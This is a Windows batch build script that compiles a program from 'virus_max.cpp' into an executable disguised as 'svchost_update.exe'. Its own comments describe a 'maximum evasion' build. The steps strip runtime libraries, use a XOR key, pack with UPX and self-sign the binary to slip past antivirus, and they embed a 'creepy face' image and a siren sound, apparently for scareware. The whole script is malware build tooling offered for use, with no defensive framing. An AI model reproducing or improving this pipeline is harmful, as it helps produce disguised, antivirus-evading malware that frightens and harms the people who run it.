@echo off
REM ============================================
REM  SVCHOST_UPDATE - MAXIMUM EVASION BUILD
REM  no CRT, no GDI+, no winmm-MCI, syscall, dyn APIs, UPX, sign
REM  (still NOT undetectable - behavior triggers AV; see notes)
REM ============================================
cd /d "%~dp0.."
if exist mingw\mingw64\bin\g++.exe set PATH=%CD%\mingw\mingw64\bin;%PATH%

echo [1/4] assets...
python scripts/convert_assets.py assets/creepy_face.jpg assets/nuclear_siren.wav > src/assets.h || ( echo asset fail & pause & exit /b 1 )

echo [2/4] resource...
windres -i src\virus.rc -o src\virus_res.o -O coff || ( echo rc fail & pause & exit /b 1 )

echo [3/4] compiling (no CRT, no GDI+, no winmm link, custom entry)...
g++ -O2 -s -mwindows -nostdlib -nostartfiles -nodefaultlibs -std=c++17 ^
    -fno-exceptions -fno-rtti -fno-stack-protector -fno-stack-check -fno-builtin ^
    -Wl,--strip-all -Wl,--gc-sections -Wl,--discard-all -Wl,--as-needed ^
    -fdata-sections -ffunction-sections ^
    -Wl,--subsystem,windows -Wl,--entry,WinMainEntry ^
    -Wl,--nxcompat -Wl,--dynamicbase -Wl,--high-entropy-va ^
    -DUNICODE -D_UNICODE -DXOR_KEY=0xB7 ^
    src\virus_max.cpp src\virus_res.o ^
    -lkernel32 -luser32 -lgdi32 -lgcc ^
    -o svchost_update.exe
if errorlevel 1 ( echo COMPILATION FAILED & pause & exit /b 1 )

echo [4/4] UPX packing (if available)...
if exist upx\upx.exe goto upx1
if exist C:\upx\upx.exe goto upx2
if exist upx.exe goto upx3
echo UPX not found (skipping). https://github.com/upx/upx/releases
goto upxdone
:upx1
upx\upx.exe --best --ultra-brk svchost_update.exe
goto upxdone
:upx2
C:\upx\upx.exe --best --ultra-brk svchost_update.exe
goto upxdone
:upx3
upx.exe --best --ultra-brk svchost_update.exe
goto upxdone
:upxdone

REM optional self-sign
if exist sign_cert.pfx if exist signtool.exe signtool.exe sign /f sign_cert.pfx /p "" svchost_update.exe

for %%f in (svchost_update.exe) do echo Success! svchost_update.exe = %%~zf bytes
echo BUILD COMPLETE (max evasion; not undetectable)
pause
